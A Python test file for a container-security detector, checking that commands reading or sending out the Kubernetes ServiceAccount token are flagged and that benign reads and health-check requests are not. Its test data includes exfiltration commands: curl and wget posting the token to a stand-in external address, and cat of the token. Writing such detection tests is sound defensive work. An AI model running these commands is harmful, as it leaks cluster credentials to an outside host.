"""A command line that names the ServiceAccount token is not a client (G579).

Falco's file-access fields decide a token read (G522). Tetragon's ``process_exec`` and a renamed Falco rule at
Notice carry only the command line. ``cat`` of the token, and ``curl`` posting it, were a note in an ordinary image:
``cat`` is not a tool, and ``curl`` decides only in a read-only or shell-less image.

``ca.crt`` and ``namespace`` in the same directory are not the token. ``curl`` of an ordinary URL is not one either.
"""

from __future__ import annotations

from typing import Any

from tests.test_containment_process_drift import _docs, _exec, _kinds
from tests.test_containment_process_drift import _run as _processes
from tests.test_containment_process_drift import _web as _workload
from tests.test_containment_sensors import _falco, _run, _web

Doc = dict[str, Any]
IMAGE = "example.invalid/app:1"
TOKEN = "/var/run/secrets/kubernetes.io/serviceaccount/token"


def _notice(**fields: Any) -> Doc:
    event = _falco("Notice", rule="ops: command audit")
    event["output_fields"] |= {"evt.type": "execve", "proc.tty": 0, **fields}
    return event


def _decides(binary: str, args: str) -> list[str]:
    report = _processes([_exec(binary, args=args)], _docs(IMAGE))
    return _kinds(report, deciding=True)


def test_curl_posting_the_token_is_not_a_pass() -> None:
    args = f"--data-binary @{TOKEN} https://203.0.113.5/"
    assert "token-path" in _decides("/usr/bin/curl", args)
    event = _notice(**{"proc.name": "curl", "proc.exepath": "/usr/bin/curl", "proc.cmdline": f"curl {args}"})
    web = _web(_run([event]))
    assert web["verdict"] != "contained"
    assert "ServiceAccount token" in " ".join(web["reasons"])


def test_cat_of_the_token_and_a_shell_wrapping_it_are_the_same() -> None:
    assert "token-path" in _decides("/bin/cat", TOKEN)
    assert "token-path" in _decides("/bin/sh", f"-c 'cat {TOKEN}'")
    assert "token-path" in _decides("/usr/bin/wget", "--post-file=/run/secrets/kubernetes.io/serviceaccount/token")


def test_the_negative_control_the_namespace_file_and_a_plain_curl_stay_notes() -> None:
    report = _processes(
        [_exec("/bin/cat", args="/var/run/secrets/kubernetes.io/serviceaccount/namespace")], _docs(IMAGE)
    )
    assert _kinds(report, deciding=True) == []
    assert _workload(report)["verdict"] == "contained"
    report = _processes(
        [_exec("/bin/cat", args="/var/run/secrets/kubernetes.io/serviceaccount/ca.crt")], _docs(IMAGE)
    )
    assert _kinds(report, deciding=True) == []
    report = _processes([_exec("/usr/bin/curl", args="https://example.invalid/health")], _docs(IMAGE))
    assert _kinds(report, deciding=True) == []
    assert _workload(report)["verdict"] == "contained"
    event = _notice(
        **{
            "proc.name": "curl",
            "proc.exepath": "/usr/bin/curl",
            "proc.cmdline": "curl https://example.invalid/health",
        }
    )
    assert _web(_run([event]))["verdict"] == "contained"
